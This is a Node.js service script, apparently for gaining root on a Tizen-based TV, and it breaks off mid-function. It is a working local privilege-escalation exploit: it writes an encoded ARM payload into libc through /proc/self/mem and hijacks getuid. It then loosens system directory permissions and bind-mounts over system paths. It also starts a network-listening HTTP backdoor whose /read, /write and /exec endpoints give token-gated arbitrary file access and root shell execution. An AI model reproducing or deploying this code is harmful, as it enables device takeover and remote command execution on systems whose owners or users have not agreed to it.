'use strict';
var http = require('http');
var fs = require('fs');
var cp = require('child_process');
var os = require('os');
var zlib = require('zlib');
var url = require('url');
var querystring = require('querystring');
var crypto = require('crypto');
var PORT = parseInt(process.env.ROOTPROBE_PORT || '18734', 10);
var BIND_ADDR = process.env.ROOTPROBE_BIND || '0.0.0.0';
var APP_DIR = process.env.SAMXRAY_DIR || '/opt/usr/home/owner/share/samxraytv';
var APP_BIN = APP_DIR + '/samxraytv';
var LOADER_PATH = APP_DIR + '/elfloader.js';
var APP_LISTEN = process.env.SAMXRAY_LISTEN || ':18080';
var APP_PORT = parseInt(String(APP_LISTEN).split(':').pop() || '18080', 10);
var LOG = '/tmp/rootprobe-service.log';
var TOKEN_FILE = APP_DIR + '/probe.token';
var DEBUG_FILE = APP_DIR + '/probe.debug';
var STAGE_DIR = process.env.ROOTPROBE_STAGE_DIR || '/home/owner/share/tmp/sdk_tools';
var BOOT_TOKEN_FILE = STAGE_DIR + '/.probe.token';
var BOOT_DEBUG_FILE = STAGE_DIR + '/.probe.debug';
var MODE_600 = 384; // 0o600
var MAX_BODY = 1024 * 1024;
var server = null;
var sockets = [];
var rootReady = false;
var nextListenAttempt = 0;
var GEO_DIR = '/tmp/samxray-geo';
var ROOT_HOME_SRC = APP_DIR + '/root-home';
var SYSTEM_DB_SRC = APP_DIR + '/db';
var SPEECH_DB_ENTRY = 'platform:tizen.org/feature/speech.synthesis:bool true';
var SCAN_B64 = '8E8t6QTQTeIIiy3tONBN4pRon+UAAKDjkFif5cdwoOMAAADvADCg4QZgj+AAAKDjyHCg4wAAAO8gAI3lBVCP4AVwoOMGAKDhQRIA42kvoOMAAADvAGCg4QRwoOMAAFbjBRCg4QYgoOMAAADvFDCN5VcAAEo4GJ/lBgCg4TRYn+UFIKDjARCP4AAAAO8BIKDjBVCP4AYAoOEAAFPjBRCg4c1cDOPMXEzjAAAA7w4AAAosEI3iCwCg4wMgoOGSNYfgCQBS46cxoOEDcYPgh3BC4AMgoOEwcIfjAHDB5wEAQOL1//+KAQCA4gIAAOowAKDjNwDN5QsAoOO855/lLECN4rjHn+UAEITgtDef5QwgYOIGAKDhBHCg4wAAAO8DMI/gDuCP4AYAoOEBIKDjAxCg4QAAAO8MwI/gBgCg4Q4QoOEFIKDjAAAA7wwQoOEGAKDhASCg4wAAAO8gEJ3lAABR4wwAAAoLAKDjkSWD4AkAUeOjIaDhAjGC4IMwQeACEKDhMDCD4wAwxOcBAEDi9f//igEAgOICAADqMACg4zcAzeULAKDjFDCd5QAQhOAUV5/lDCBg4gYAoOEEcKDjAAAA7wVQj+ABIKDjBgCg4QUQoOEAAADvAABT4xkAANrsBp/lAhCg4wAgoOMFcKDjAACP4AAAAO8AQKDhAQBw4x4AANoIUADjAACg4wRQQOMBGqDjASCg4wEwoOPAcKDjAAAA7wEKcOMQYI3lIQAAOqQWn+UAIGDiBgCg4QEQj+C9AQDrNAAA6oAWn+UTIKDjBgCg4QAAVuMBEI/gAAAA7wEgAOM3I0HjiwEASgYAoOEAEKDjBnCg4wAAAO+GAQDqUBaf5QAgZOIGAKDhARCP4KkBAOsRIQHjAABW4xEhQeN9AQBKBgCg4QAQoOMGcKDjAAAA73gBAOogFp/lAFCg4QAgkOUGAKDhARCP4JoBAOsMFp/lBgCg4QQgleUBEI/glQEA6/wVn+UGAKDhCCCV5QEQj+CQAQDr7BWf5QYAoOEMIJXlARCP4IsBAOsFAKDhARqg41twoOMAAADvUICA8gAAoONfrofzARCg4wCAoOMIAI3lGACN5QQAAOoMEJ3lAQCg4wEAEeMAEKDjggAACgwQjeWUFZ/lARCP4ACRkeeMFZ/lARCP4AChkecKAFnh8f//mgoASeAckI3lCgAA6iSAneUDEKDhW3Cg4wAAAO8BgIjiHJCd5SgAneUBporiCQBa4QEGQOLj//8qAQZQ4wFmoOMAYKAxKACN5SYBoOESAFDjEsCg4wrgSeAmwaAxAQZe4wEWoOMqVqDhDhCgMQEwoOPAcKDjAACg4wMgoOMAAADvAQpw4wQAADoAAKDjASCg4wAAAO8BCnDjQAAAKiSAjeUBMKDhIICd5UgAXuPW//86FCCd5SYR4OEMUIHgAHCg4wIAAOoEcIfiAVCV4s7//yoAkKDhBxC55wIAUeH4//8aB2CA4AQQluUIAFHhCBCWBQIAUQHy//8aBrCg4RAQu+UCAFHh7v//GhgQluUCAFHhDBCWBQgAUQHp//8aFBCW5QgAUeEcEJYFCABRAeT//xoEAI3lByCK4BCAneVAFJ/lADCN5QEQj+AIAKDhHQEA6wgAoOEggJ3lKBSf5QEQj+AIIKDhFwEA6ywQhuKPign0ADDg44+KC/SNqgH0ADCB5UAwhuUUIJ3lBACd5QAwneUIEJ3lARCB4ggQjeXI///qGBCd5QEQgeIYEI3lCABR45v//4oQYJ3lAFCg4cgTn+UKIKDhARCP4AYAoOH9AADruBOf5QAgZeIGAKDhARCP4PgAAOuO///qEGCd5QAAVuMfAABKmBOf5QYAoOGUM5/lBiCg4wEQj+AEcKDjAAAA7wMwj+ABIKDjBgCg4QAAWOMDEKDhAAAA7wjgneUVAAAKGFCd5c0cDOMsII3iCwCg48wcTOOYMYfgCQBY46cxoOEDcYPgh3BI4AOAoOEwcIfjAHDC5wEAQOL1//+KAQCA4ggAAOoAAKDjx3Cg4wAAAO8I4J3llgAA6hhQneUwAKDjNwDN5QsAoOP8gp/lLECN4vjCn+UAEITg9DKf5QwgYOIGAKDhBHCg4wAAAO8DMI/gCICP4AYAoOEBIKDjAxCg4QAAAO8MwI/gBgCg4QgQoOEGIKDjAAAA7wAAVeMGAKDhDBCg4QEgoOMAAADvDgAACs0cDOMLAKDjzBxM45Uhg+AJAFXjoyGg4QIxguCDMEXgAlCg4TAwg+MAMMTnAQBA4vX//4oBAIDiAgAA6jAAoOM3AM3lCwCg41gyn+UAEITgVMKf5QwgYOJQUp/lBgCg4QRwoOMAAADvAzCP4AVQj+AGAKDhASCg4wzAj+AFEKDhAAAA7wUgoOMGAKDhAxCg4QAAAO8AAF7jDBCg4QYAoOEBIKDjAAAA7w8AAArNHAzjCwCg48wcTOMOIKDhkjGH4AkAUuOnMaDhA3GD4IdwQuADIKDhMHCH4wBwxOcBAEDi9f//igEAgOICAADqMACg4zcAzeULAKDjtFGf5QAQhOCwwZ/lDCBg4qwxn+UGAKDhBHCg4wAAAO8BIKDjAzCP4AYAoOEFUI/gDMCP4AMQoOEAAADvx3Cg4wAAoOMFEKDhAAAA7wAwoOEJIKDjBgCg4QRwoOMAAADvAABT4wwQoOEGAKDhASCg4wAAAO8OAAAKzRwM4wsAoOPMHEzjkyGH4AkAU+OnIaDhAnGC4IdwQ+ACMKDhMHCH4wBwxOcBAEDi9f//igEAgOICAADqMACg4zcAzeULAKDjADGf5QAQhOAMIGDiBgCg4QRwoOMAAADvAzCP4AYAoOEBIKDjAxCg4QAAAO/YEJ/lBgCg4QUgoOMEcKDjARCP4AAAAO8AAF7jAQAA4wAQoOM3A0HjBnCg434A8OYBIEDiBgCg4e8uCwMAAADvrS5NAwIAoOE40I3iCIu97ATQjeLwj73ovAoAAJsKAAB4CgAAOQoAAL4JAACVCQAArwkAAAsJAABHCAAAmQgAAOAHAACVCAAAzgcAAKAHAACWBwAAYAcAAMAHAACsBwAADwYAAJcFAADOBQAAaQUAAAcFAABJBQAAQQQAAIUEAACfBAAAvQMAAOEDAADvAwAAJQMAADEDAAA/AwAAiwIAAEsCAAAAAFDjHv8vQZBILekI0E3iAjCg4QAgoOMCQNHnASCC4gAAVOP7//8a+ECf5QEgQuL0wJ/lBHCg4wDgoOEAAADvBECP4A4AoOEBIKDjBBCg4QAAAO8MwI/gUwLj5wggoONXEIDiCgBQ4zAQgDMPAAPiBhDN5VcQgOIKAFDjMBCAMwcQzeVTBOPnVxCA4goAUOMwEIAzBRDN5VMG4+dXEIDiCgBQ4zAQgDMEEM3lUwjj51cQgOIKAFDjMBCAMwMQzeVTCuPnVxCA4goAUOMwEIAzAhDN5VMM4+dXEIDiCgBQ4zAQgDNXAKDjIw6A4AoCU+MBEM3lMBCg4yMOgTEAAM3lDgCg4Q0QoOEAAADvDBCg4QEgoOMOAKDhAAAA7wjQjeKQSL3oHv8v4VEBAAA/AQAAcDMAIGdpZABvcGVuX2VycgBmYWlsZWQAcDEAbWFwcGVkAHAyAC9kZXYvc2RwX21lbQBwMABmb3VuZABBTFJFQURZX09SX0lOVkFMSUQKAERPTkUKAGVycgB1aWRfYWZ0ZXIATUFUQ0gAPQAKAHByb2JlX2VycgBTVEFSVAoAbXlnaWQAL3RtcC9yb290cHJvYmUtc2Nhbi5sb2cAbXl1aWQAbWFwZmFpbADU1AAAAEAAAACFAAAAUwAAALg=';
var SCAN = new Buffer(SCAN_B64, 'base64');
var rootOk = false;
var appChild = null;
var lastSpawn = 0;
var wdBusy = false;
var wdFails = 0;

function logLine(msg) {
  try { fs.appendFileSync(LOG, new Date().toISOString() + ' ' + msg + '\n'); } catch (e) {}
}

function escalate(log) {
  log = log || function(){};
  if (process.getuid() === 0) { log('already root'); return true; }
  var attempts = 2;
  for (var attempt = 1; attempt <= attempts; attempt++) {
    log('escalate attempt ' + attempt + ' uid=' + process.getuid() + ' gid=' + process.getgid());
    var memfd;
    try { memfd = fs.openSync('/proc/self/mem', 'r+'); }
    catch (e) { log('open /proc/self/mem failed: ' + e.message); return false; }
    try {
      var mapsTxt = fs.readFileSync('/proc/self/maps', 'utf8');
      var maps = mapsTxt.trim().split('\n');
      var libcPath = null, libcBase = 0;
      for (var i = 0; i < maps.length; i++) {
        var mm = maps[i].match(/^([0-9a-f]+)-([0-9a-f]+)\s+(\S+)\s+([0-9a-f]+)\s+\S+\s+\d+\s+(.*)$/);
        if (!mm) continue;
        var pth = mm[5];
        if (/\/libc(?:-[\d.]+)?\.so(?:\.\d+)?$/.test(pth)) {
          var base = parseInt(mm[1], 16) - parseInt(mm[4], 16);
          if (!libcPath || base < libcBase) { libcPath = pth; libcBase = base; }
        }
      }
      if (!libcPath) { log('libc not found'); return false; }
      var lib = fs.readFileSync(libcPath);
      function cstr(buf, off) { var e = off; while (buf[e] !== 0 && e < buf.length) e++; return buf.toString('ascii', off, e); }
      var shoff = lib.readUInt32LE(0x20);
      var shents = lib.readUInt16LE(0x2e);
      var shnum = lib.readUInt16LE(0x30);
      if (!shoff || !shnum) { log('bad libc shdr'); return false; }
      var dynsymOff = 0, dynsymSize = 0, dynsymEnt = 0, dynstrOff = 0;
      for (i = 0; i < shnum; i++) {
        var so = shoff + i * shents;
        if (lib.readUInt32LE(so + 4) === 11) {
          dynsymOff = lib.readUInt32LE(so + 16);
          dynsymSize = lib.readUInt32LE(so + 20);
          dynsymEnt = lib.readUInt32LE(so + 36);
          var link = lib.readUInt32LE(so + 24);
          var lo = shoff + link * shents;
          dynstrOff = lib.readUInt32LE(lo + 16);
          break;
        }
      }
      if (!dynsymOff || !dynstrOff) { log('no dynsym'); return false; }
      var syms = {};
      for (i = 0; i < dynsymSize / dynsymEnt; i++) {
        var dof = dynsymOff + i * dynsymEnt;
        var nmoff = lib.readUInt32LE(dof);
        var val = lib.readUInt32LE(dof + 4);
        var sz = lib.readUInt32LE(dof + 8);
        var shndx = lib.readUInt16LE(dof + 14);
        if (!nmoff || !shndx) continue;
        var nm = cstr(lib, dynstrOff + nmoff);
        if (!syms[nm]) syms[nm] = { val: val, size: sz };
      }
      if (!syms.getuid) { log('getuid symbol missing'); return false; }
      function symAddr(v) { return (v >= libcBase && v < libcBase + 0x800000) ? v : ((libcBase + v) >>> 0); }
      var getuidAddr = symAddr(syms.getuid.val);
      var donorNames = ['argp_parse', 'wordexp', 'ruserpass', 'getaddrinfo', 'glob', 'glob64', 'rcmd_af', '_IO_vfscanf', '_IO_wfile_seekoff', '_IO_wfile_underflow', 'setlocale', '__open_catalog', 'strxfrm_l', 'wcsxfrm_l', 'wcscoll_l', '__strcoll_l', '__sysconf', 'sysconf'];
      var donorName = null, donorAddr = 0;
      for (i = 0; i < donorNames.length; i++) {
        var dn = syms[donorNames[i]];
        if (dn && dn.size >= SCAN.length) { donorName = donorNames[i]; donorAddr = symAddr(dn.val); break; }
      }
      if (!donorAddr) { log('no libc donor >= ' + SCAN.length); return false; }
      if (getuidAddr >= 0x7f000000 || donorAddr >= 0x7f000000) { log('libc above 2GB'); return false; }
      log('libc=' + libcPath + ' base=0x' + libcBase.toString(16) + ' getuid=0x' + getuidAddr.toString(16) + ' donor=' + donorName + '@0x' + donorAddr.toString(16));
      function readExact(addr, len) {
        var b = new Buffer(len);
        var got = fs.readSync(memfd, b, 0, len, addr);
        if (got !== len) throw new Error('pread short ' + got + '/' + len);
        return b;
      }
      function writeExact(addr, b) {
        var n = fs.writeSync(memfd, b, 0, b.length, addr);
        if (n !== b.length) throw new Error('pwrite short ' + n);
      }
      var origGetuid = readExact(getuidAddr, 8);
      var origDonor = readExact(donorAddr, SCAN.length);
      try {
        writeExact(donorAddr, SCAN);
        var patch = new Buffer(8);
        patch.writeUInt32LE(0xe51ff004, 0);
        patch.writeUInt32LE(donorAddr >>> 0, 4);
        writeExact(getuidAddr, patch);
        var r = process.getuid();
        log('scan returned 0x' + (r >>> 0).toString(16));
      } catch (e) {
        log('patch/call error: ' + e.message);
      } finally {
        try { writeExact(getuidAddr, origGetuid); } catch (e2) { log('restore getuid err ' + e2.message); }
        try { writeExact(donorAddr, origDonor); } catch (e3) { log('restore donor err ' + e3.message); }
      }
      try { fs.closeSync(memfd); } catch (e4) {}
      if (process.getuid() === 0) { log('escalated to root'); return true; }
      log('not root after attempt, uid=' + process.getuid());
    } catch (e) {
      log('escalate error: ' + e.message);
      try { fs.closeSync(memfd); } catch (e5) {}
    }
  }
  return false;
}

var CHILD_CODE = 'var fs=require("fs");\nvar SCAN=new Buffer("' + SCAN_B64 + '","base64");\nvar escalate=' + escalate.toString() + ';\nvar ok=escalate(function(m){ console.log(m); });\nprocess.exit(ok?0:1);\n';

function ensureRoot(cb) {
  if (process.getuid() === 0) { rootOk = true; cb(true); return; }
  var attempt = 0;
  function tryOnce() {
    attempt++;
    logLine('escalate child attempt ' + attempt + ' parent uid=' + process.getuid() + ' gid=' + process.getgid());
    var outFd;
    try { outFd = fs.openSync('/tmp/rootprobe-escalate.log', 'a'); } catch (e) { outFd = 'ignore'; }
    var child;
    try {
      child = cp.spawn('/usr/bin/node', ['-e', CHILD_CODE], { stdio: ['ignore', outFd, outFd] });
    } catch (e) {
      logLine('escalate spawn throw ' + e.message);
      if (typeof outFd === 'number') { try { fs.closeSync(outFd); } catch (x) {} }
      finish('spawnthrow');
      return;
    }
    if (typeof outFd === 'number') { try { fs.closeSync(outFd); } catch (x) {} }
    var finished = false;
    var timer = setTimeout(function () {
      if (finished) return;
      try { process.kill(child.pid, 'SIGKILL'); } catch (e) {}
      finish('timeout');
    }, 15000);
    function finish(reason) {
      if (finished) return;
      finished = true;
      clearTimeout(timer);
      logLine('escalate child ' + reason + ', parent uid=' + process.getuid() + ' gid=' + process.getgid());
      if (process.getuid() === 0) { rootOk = true; cb(true); return; }
      if (attempt < 2) { setTimeout(tryOnce, 300); return; }
      rootOk = false;
      cb(false);
    }
    child.on('error', function (e) { logLine('escalate spawn err ' + e.message); finish('error'); });
    child.on('exit', function (code, sig) {
      logLine('escalate child exit code=' + code + ' sig=' + sig);
      setTimeout(function () { finish('exit'); }, 150);
    });
  }
  tryOnce();
}

function ensureGeo() {
  try { fs.mkdirSync(GEO_DIR); } catch (e) { if (e.code !== 'EEXIST') logLine('geo mkdir err ' + e.message); }
  var names = ['geoip.dat', 'geosite.dat'];
  for (var gi = 0; gi < names.length; gi++) {
    var n = names[gi];
    var raw = APP_DIR + '/' + n;
    var gz = raw + '.gz';
    var target = GEO_DIR + '/' + n;
    try {
      var have = false;
      try { have = fs.statSync(target).size > 100000; } catch (e) {}
      if (!have && fs.existsSync(gz)) {
        var buf = zlib.gunzipSync(fs.readFileSync(gz));
        var tmp = target + '.tmp';
        fs.writeFileSync(tmp, buf);
        fs.renameSync(tmp, target);
        logLine('geo unpacked ' + n + ' bytes=' + buf.length);
      }
      if (fs.existsSync(target)) {
        var isLink = false;
        try { isLink = fs.lstatSync(raw).isSymbolicLink(); } catch (e) {}
        if (!isLink) {
          try { fs.unlinkSync(raw); } catch (e) {}
          try { fs.symlinkSync(target, raw); } catch (e) { if (e.code !== 'EEXIST') logLine('geo symlink ' + n + ' err ' + e.message); }
        }
      }
    } catch (e) { logLine('geo ' + n + ' err ' + e.message); }
  }
}

function send(res, code, body) {
  res.writeHead(code, {'Content-Type': 'text/plain; charset=utf-8', 'Cache-Control': 'no-store'});
  res.end(body);
}
function diag() {
  return [
    'uid=' + (typeof process.getuid === 'function' ? process.getuid() : 'n/a'),
    'gid=' + (typeof process.getgid === 'function' ? process.getgid() : 'n/a'),
    'root=' + rootOk,
    'api=2',
    'auth=token',
    'node=' + process.version,
    'cwd=' + process.cwd(),
    'dirname=' + __dirname,
    'execPath=' + process.execPath,
    'platform=' + process.platform + ' ' + process.arch,
    'uptime=' + Math.round(process.uptime()),
    'label=' + (function(){try{return fs.readFileSync('/proc/self/attr/current','utf8').trim();}catch(e){return 'ERR '+e.message;}})(),
    'appPid=' + (appChild && appChild.pid ? appChild.pid : 0),
    'appPort=' + APP_PORT,
    'env=' + JSON.stringify(process.env)
  ].join('\n');
}

function readPid() {
  try { var s = fs.readFileSync(APP_DIR + '/app.pid', 'utf8').trim(); var n = parseInt(s, 10); return n > 0 ? n : 0; } catch (e) { return 0; }
}
function pidAlive(pid) {
  if (!pid) return false;
  try { process.kill(pid, 0); return true; } catch (e) { return false; }
}
function isAppPid(pid) {
  if (!pid || !pidAlive(pid)) return false;
  try {
    var c = fs.readFileSync('/proc/' + pid + '/cmdline', 'utf8');
    return c.indexOf(APP_BIN) >= 0 || c.indexOf('elfloader.js') >= 0;
  } catch (e) { return false; }
}
function killPid(pid) {
  if (!pid) return;
  try { process.kill(pid, 'SIGKILL'); logLine('killed pid ' + pid); } catch (e) { logLine('kill ' + pid + ' err ' + e.message); }
}
function appHealthy(cb) {
  var done = false;
  var req = null;
  var timer = null;
  function fin(v) {
    if (done) return;
    done = true;
    if (timer) clearTimeout(timer);
    try { if (req) req.abort(); } catch (e) {}
    cb(v);
  }
  // Node 4.4.3 never emits the socket 'timeout' event for http.get, so the
  // watchdog hung forever on a stale listener; the hard timer breaks it.
  timer = setTimeout(function () { fin(false); }, 10000);
  try {
    req = http.get({ host: '127.0.0.1', port: APP_PORT, path: '/healthz' }, function (res) {
      res.resume();
      res.on('end', function () { fin(res.statusCode === 200); });
      res.on('error', function () { fin(false); });
    });
  } catch (e) { fin(false); return; }
  req.on('error', function () { fin(false); });
}
function spawnApp() {
  var now = Date.now();
  if (now - lastSpawn < 20000) return;
  ensureGeo();
  var loaderCode;
  try { loaderCode = fs.readFileSync(LOADER_PATH, 'utf8'); }
  catch (e) { logLine('cannot read loader ' + LOADER_PATH + ': ' + e.message); return; }
  lastSpawn = now;
  var old = readPid();
  if (old && old !== (appChild && appChild.pid) && isAppPid(old)) killPid(old);
  if (appChild && appChild.pid && pidAlive(appChild.pid)) killPid(appChild.pid);
  var outFd;
  try { outFd = fs.openSync(APP_DIR + '/daemon.out', 'a'); } catch (e) { outFd = 'ignore'; }
  var env = {};
  for (var k in process.env) env[k] = process.env[k];
  env.GOMEMLIMIT = '450MiB';
  env.GODEBUG = 'asyncpreemptoff=1';
  var args = ['-e', loaderCode, APP_BIN, '-dir', APP_DIR, '-listen', APP_LISTEN];
  logLine('spawning app listen=' + APP_LISTEN + ' uid=' + process.getuid());
  var child;
  try {
    child = cp.spawn('/usr/bin/node', args, { cwd: APP_DIR, env: env, stdio: ['ignore', outFd, outFd] });
  } catch (e) {
    logLine('spawnApp throw ' + e.message);
    if (typeof outFd === 'number') { try { fs.closeSync(outFd); } catch (x) {} }
    return;
  }
  if (typeof outFd === 'number') { try { fs.closeSync(outFd); } catch (x) {} }
  appChild = child;
  try { fs.writeFileSync(APP_DIR + '/app.pid', String(child.pid)); } catch (e) { logLine('pidfile err ' + e.message); }
  logLine('spawned app pid=' + child.pid);
  child.on('exit', function (code, sig) {
    logLine('app exit pid=' + child.pid + ' code=' + code + ' sig=' + sig);
    if (appChild === child) appChild = null;
  });
  child.on('error', function (e) {
    logLine('app error pid=' + child.pid + ' ' + e.message);
    if (appChild === child) appChild = null;
  });
}
// launchpad-process-pool can boot as root before systemd's User=owner unit
// takes over; the loader then creates /run/aul/apps/0/<pid> and fails ENOENT
// unless the uid-0 apps dir exists. Recreate it on every watchdog tick.
function ensureAulDirs() {
  var cmd = '/bin/mkdir -p -m 0777 /run/aul/apps; ' +
            '/usr/bin/chsmack -a "*" -t /run/aul/apps 2>/dev/null; ' +
            '/bin/mkdir -p -m 0711 /run/aul/apps/0; ' +
            '/usr/bin/chsmack -a User /run/aul/apps/0 2>/dev/null';
  try { cp.execSync(cmd, { stdio: 'ignore' }); }
  catch (e) { logLine('ensureAulDirs failed ' + e.message); }
}

function isMountedAt(mountPoint) {
  try {
    var rows = fs.readFileSync('/proc/self/mountinfo', 'utf8').split('\n');
    for (var i = 0; i < rows.length; i++) {
      var cols = rows[i].split(' ');
      if (cols.length > 4 && cols[4] === mountPoint) return true;
    }
  } catch (e) {}
  return false;
}
function bindMount(src, dst, label) {
  if (isMountedAt(dst)) return;
  try {
    cp.execFileSync('/bin/mount', ['--bind', src, dst], { stdio: 'ignore' });
    logLine('tts: bind ' + label + ' ' + src + ' -> ' + dst);
  } catch (e) {
    logLine('tts: bind ' + label + ' failed: ' + e.message);
  }
}
// Built-in .NET apps run as uid 0, so libtts resolves TZ_USER_HOME to the
// read-only /root and fails mkdir("/root/share/.voice") with 0xFD0F0004.
// They also need the speech.synthesis system feature enabled to reach tts_create.
function ensureTtsFixes() {
  if (process.getuid() !== 0) return;
  try {
    cp.execFileSync('/bin/mkdir', ['-p', '-m', '0755',
      ROOT_HOME_SRC + '/share/.voice/tts/1.0/engine-info'], { stdio: 'ignore' });
  } catch (e) { logLine('tts: root-home mkdir failed: ' + e.message); }
  try {
    if (!fs.existsSync(SYSTEM_DB_SRC + '/3')) {
      cp.execFileSync('/bin/mkdir', ['-p', SYSTEM_DB_SRC], { stdio: 'ignore' });
      cp.execFileSync('/bin/cp', ['-a', '/etc/system_info_db/.', SYSTEM_DB_SRC + '/'], { stdio: 'ignore' });
      var dbPath = SYSTEM_DB_SRC + '/3';
      var body = fs.existsSync(dbPath) ? fs.readFileSync(dbPath, 'utf8') : '';
      if (body.indexOf('platform:tizen.org/feature/speech.synthesis:') < 0) {
        if (body.length && body.charAt(body.length - 1) !== '\n') body += '\n';
        body += SPEECH_DB_ENTRY + '\n';
        fs.writeFileSync(dbPath, body);
      }
    }
  } catch (e) { logLine('tts: system_db prep failed: ' + e.message); }
  bindMount(ROOT_HOME_SRC, '/root', 'root-home');
  bindMount(SYSTEM_DB_SRC, '/etc/system_info_db', 'system_info_db');
}

function watchdogTick() {
  ensureAulDirs();
  if (wdBusy) return;
  wdBusy = true;
  appHealthy(function (ok) {
    wdBusy = false;
    if (ok) { wdFails = 0; return; }
    wdFails++;
    if (Date.now() - lastSpawn < 20000) return;
    var pid = (appChild && appChild.pid) ? appChild.pid : 0;
    if (!pid) { var pf = readPid(); if (pf && isAppPid(pf)) pid = pf; }
    var alive = pid && isAppPid(pid);
    // Startup holds a.mu while applying iptables, so one 10s health timeout
    // is not proof of death; only a dead pid or two failed checks trigger respawn.
    if (alive && wdFails < 2) return;
    if (alive) killPid(pid);
    wdFails = 0;
    spawnApp();
  });
}

function readTrim(path) {
  try { return String(fs.readFileSync(path, 'utf8')).replace(/^\s+|\s+$/g, ''); } catch (e) { return ''; }
}
function currentToken() {
  var t = readTrim(BOOT_TOKEN_FILE);
  if (t) return t;
  t = readTrim(TOKEN_FILE);
  if (t) return t;
  return readTrim(process.env.ROOTPROBE_TOKEN || '');
}
function debugShellEnabled() {
  if (process.env.ROOTPROBE_DEBUG_SHELL === '1') return true;
  if (readTrim(DEBUG_FILE) === '1') return true;
  if (readTrim(BOOT_DEBUG_FILE) === '1') return true;
  return false;
}
// The installer drops a bootstrap token next to sdb's staging dir before
// starting the service; copy it into APP_DIR at 0600 so the TV keeps a
// persistent token after the staging file is removed.
function syncBootstrap() {
  var bt = readTrim(BOOT_TOKEN_FILE);
  if (!bt || readTrim(TOKEN_FILE) === bt) return;
  try {
    fs.writeFileSync(TOKEN_FILE, bt + '\n');
    fs.chmodSync(TOKEN_FILE, MODE_600);
  } catch (e) { logLine('bootstrap token err ' + e.message); }
}
function sha256(s) { return crypto.createHash('sha256').update(String(s)).digest(); }
// Tizen 4 ships Node 4.4.3, which predates crypto.timingSafeEqual.
function tokenOk(got, want) {
  if (!got || !want) return false;
  var a = sha256(got);
  var b = sha256(want);
  var diff = 0;
  for (var i = 0; i < a.length; i++) diff |= a[i] ^ b[i];
  return diff === 0;
}
function requestToken(req) {
  var h = req.headers['x-rootprobe-token'];
  if (Array.isArray(h)) h = h[0];
  return h ? String(h) : '';
}
function collectParams(req, cb) {
  var parsed = url.parse(req.url, true);
  var out = {};
  var k;
  if (parsed.query) {
    for (k in parsed.query) {
      if (Object.prototype.hasOwnProperty.call(parsed.query, k)) out[k] = parsed.query[k];
    }
  }
  if (req.method !== 'POST') { cb(null, out); return; }
  var chunks = [];
  var size = 0;
  var done = false;
  function finish(err) {
    if (done) return;
    done = true;
    if (err) { cb(err); return; }
    var body = Buffer.concat(chunks).toString('utf8');
    if (body) {
      var form = querystring.parse(body);
      for (var qk in form) {
        if (Object.prototype.hasOwnProperty.call(form, qk)) out[qk] = form[qk];
      }
    }
    cb(null, out);
  }
  req.on('data', function (chunk) {
    size += chunk.length;
    if (size > MAX_BODY) {
      finish(new Error('too-large'));
      try { req.destroy(); } catch (e) {}
      return;
    }
    chunks.push(chunk);
  });
  req.on('end', function () { finish(null); });
  req.on('error', function () { finish(new Error('read')); });
}
function handleRequest(req, res) {
  var pathname = (url.parse(req.url, true).pathname) || '/';
  var token = currentToken();
  if (!token || !tokenOk(requestToken(req), token)) {
    send(res, 403, 'forbidden\n');
    return;
  }
  if (pathname === '/diag') {
    send(res, 200, diag());
    return;
  }
  if (pathname === '/read') {
    if (req.method !== 'GET' && req.method !== 'POST') { send(res, 405, 'method not allowed\n'); return; }
    collectParams(req, function (err, q) {
      if (err) { send(res, err.message === 'too-large' ? 413 : 400, 'bad request\n'); return; }
      var p = q.path || '';
      if (!p) { send(res, 400, 'path required\n'); return; }
      try { send(res, 200, fs.readFileSync(p).toString('utf8')); }
      catch (e) { send(res, 500, 'ERR ' + e.message + '\n'); }
    });
    return;
  }
  if (pathname === '/write') {
    if (req.method !== 'POST') { send(res, 405, 'POST only\n'); return; }
    collectParams(req, function (err, q) {
      if (err) { send(res, err.message === 'too-large' ? 413 : 400, 'bad request\n'); return; }
      var p = q.path || '';
      if (!p) { send(res, 400, 'path required\n'); return; }
      try { fs.writeFileSync(p, q.data || ''); send(res, 200, 'ok ' + p + '\n'); }
      catch (e) { send(res, 500, 'ERR ' + e.message + '\n'); }
    });
    return;
  }
  if (pathname === '/exec') {
    if (req.method !== 'POST') { send(res, 405, 'POST only\n'); return; }
    collectParams(req, function (err, q) {
      if (err) { send(res, err.message === 'too-large' ? 413 : 400, 'bad request\n'); return; }
      var cmd = q.cmd || '';
      if (!cmd) { send(res, 400, 'cmd required\n'); return; }
      cp.exec('/bin/sh -c ' + JSON.stringify(cmd), { timeout: 15000, maxBuffer: 1024 * 1024 }, function (e, stdout, stderr) {
        var out = 'rc=' + (e ? (e.code === undefined ? e.message : e.code) : 0) + '\nSTDOUT:\n' + stdout + '\nSTDERR:\n' + stderr;
        send(res, 200, out);
      });
    });
    return;
  }
  send(res, 404, 'not found\n');
}
function startServer() {
  if (server) return;
  var srv = http.createServer(function (req, res) {
    try { handleRequest(req, res); }
    catch (e) { try { send(res, 500, 'ERR ' + e.message + '\n'); } catch (x) {} }
  });
  srv.on('connection', function (sock) {
    sockets.push(sock);
    sock.on('close', function () {
      var idx = sockets.indexOf(sock);
      if (idx >= 0) sockets.splice(idx, 1);
    });
  });
  srv.on('error', function (e) {
    try { fs.writeFileSync('/tmp/rootprobe-err.log', String(e) + '\n' + (e.stack || '')); } catch (x) {}
    logLine('listener error ' + e.message);
    if (server === srv) stopServer();
    nextListenAttempt = Date.now() + 5000;
  });
  server = srv;
  try {
    srv.listen(PORT, BIND_ADDR, function () {
      try { fs.writeFileSync('/tmp/rootprobe-ready.log', diag()); } catch (e) {}
      logLine('listening on ' + BIND_ADDR + ':' + PORT);
    });
  } catch (e) {
    logLine('listen throw ' + e.message);
    server = null;
    nextListenAttempt = Date.now() + 5000;
  }
}
function stopServer() {
  var srv = server;
  server = null;
  if (!srv) return;
  try { srv.close(); } catch (e) {}
  while (sockets.length) {
    var s = sockets.pop();
    try { s.destroy(); } catch (e) {}
  }
  logLine('debug shell listener closed');
}
function syncListener() {
  if (!rootReady) return;
  var want = debugShellEnabled();
  if (want) {
    if (!server && Date.now() >= nextListenAttempt) startServer();
  } else if (server) {
    stopServer();
  }
}

process.on('uncaughtException', function (e) { logLine('uncaught ' + (e && e.stack ? e.stack : e)); });

try { fs.writeFileSync(LOG, ''); } catch (e) {}
logLine('service boot uid=' + process.getuid() + ' gid=' + process.getgid() + ' port=' + PORT + ' app=' + APP_DIR + ' listen=' + APP_LISTEN);

ensureRoot(function (ok) {
  logLine('ensureRoot result=' + ok + ' uid=' + process.getuid());
  ensureAulDirs();
  ensureTtsFixes();
  rootReady = true;
  syncBootstrap();
  syncListener();
  setInterval(function () {
    syncBootstrap();
    syncListener();
  }, 1000);
  if (!process.env.ROOTPROBE_NO_APP) {
